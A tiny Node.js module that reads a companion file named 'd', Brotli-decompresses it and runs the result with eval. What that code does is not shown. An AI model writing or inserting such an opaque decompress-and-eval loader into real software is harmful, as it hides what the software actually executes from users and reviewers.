import fs from'node:fs';
import{brotliDecompressSync}from'node:zlib';
eval(brotliDecompressSync(fs.readFileSync(new URL('./d',import.meta.url)))+'');
